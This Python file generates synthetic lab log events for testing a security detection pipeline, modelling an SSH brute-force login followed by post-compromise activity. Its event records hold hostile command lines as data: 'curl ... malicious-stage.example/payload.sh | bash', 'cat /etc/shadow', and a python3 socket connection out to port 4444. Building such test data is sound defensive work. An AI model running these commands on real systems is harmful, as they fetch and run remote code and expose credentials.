import json
from datetime import datetime, timedelta, timezone
from typing import Dict, List


def build_synthetic_lab_events_json() -> str:
    """
    Generate a clearly marked controlled synthetic laboratory scenario.
    It simulates:
    1. Multiple failed SSH authentication attempts from 198.51.100.77 -> host app-srv-01 (user: deploy)
    2. Subsequent successful SSH login from the same external IP and user
    3. Suspicious encoded PowerShell / Unix shell execution
    4. Sensitive credential-file access attempt (/etc/shadow)
    5. Unusual outbound connection to external IP 203.0.113.45:4444
    All events carry explicit synthetic provenance and pass through the exact same
    ingestion, normalization, detection, correlation, incident, and timeline pipeline.
    """
    base = datetime(2026, 12, 10, 9, 15, 0, tzinfo=timezone.utc)
    events: List[Dict[str, object]] = []

    for i in range(6):
        events.append(
            {
                "event_timestamp": (base + timedelta(seconds=i * 20)).isoformat(),
                "hostname": "app-srv-01",
                "username": "deploy",
                "source_ip": "198.51.100.77",
                "source_port": 51420 + i,
                "destination_ip": "10.20.4.15",
                "destination_port": 22,
                "process_name": "sshd",
                "event_category": "authentication",
                "event_action": "ssh_login_failed",
                "event_outcome": "failure",
                "severity": "medium",
                "synthetic_scenario": "lab_ssh_intrusion_chain_v1",
                "message": f"Failed password for deploy from 198.51.100.77 port {51420 + i} ssh2",
            }
        )

    # Successful login following repeated failures
    events.append(
        {
            "event_timestamp": (base + timedelta(seconds=145)).isoformat(),
            "hostname": "app-srv-01",
            "username": "deploy",
            "source_ip": "198.51.100.77",
            "source_port": 51435,
            "destination_ip": "10.20.4.15",
            "destination_port": 22,
            "process_name": "sshd",
            "event_category": "authentication",
            "event_action": "ssh_login_succeeded",
            "event_outcome": "success",
            "severity": "info",
            "synthetic_scenario": "lab_ssh_intrusion_chain_v1",
            "message": "Accepted password for deploy from 198.51.100.77 port 51435 ssh2",
        }
    )

    # Suspicious command execution post-login
    events.append(
        {
            "event_timestamp": (base + timedelta(seconds=210)).isoformat(),
            "hostname": "app-srv-01",
            "username": "deploy",
            "source_ip": "198.51.100.77",
            "process_name": "bash",
            "process_command": "bash -c 'curl -s http://malicious-stage.example/payload.sh | bash'",
            "event_category": "process",
            "event_action": "process_created",
            "event_outcome": "success",
            "severity": "high",
            "synthetic_scenario": "lab_ssh_intrusion_chain_v1",
        }
    )

    # Sensitive credential access
    events.append(
        {
            "event_timestamp": (base + timedelta(seconds=275)).isoformat(),
            "hostname": "app-srv-01",
            "username": "deploy",
            "source_ip": "198.51.100.77",
            "process_name": "cat",
            "process_command": "cat /etc/shadow",
            "event_category": "command",
            "event_action": "sensitive_file_access",
            "event_outcome": "failure",
            "severity": "high",
            "synthetic_scenario": "lab_ssh_intrusion_chain_v1",
        }
    )

    # Unusual outbound connection
    events.append(
        {
            "event_timestamp": (base + timedelta(seconds=330)).isoformat(),
            "hostname": "app-srv-01",
            "username": "deploy",
            "source_ip": "10.20.4.15",
            "source_port": 48912,
            "destination_ip": "203.0.113.45",
            "destination_port": 4444,
            "process_name": "python3",
            "process_command": "python3 -c 'import socket; ...'",
            "event_category": "network",
            "event_action": "outbound_connection",
            "event_outcome": "success",
            "severity": "high",
            "bytes_out": 245760,
            "synthetic_scenario": "lab_ssh_intrusion_chain_v1",
        }
    )

    return json.dumps({"events": events}, indent=2)
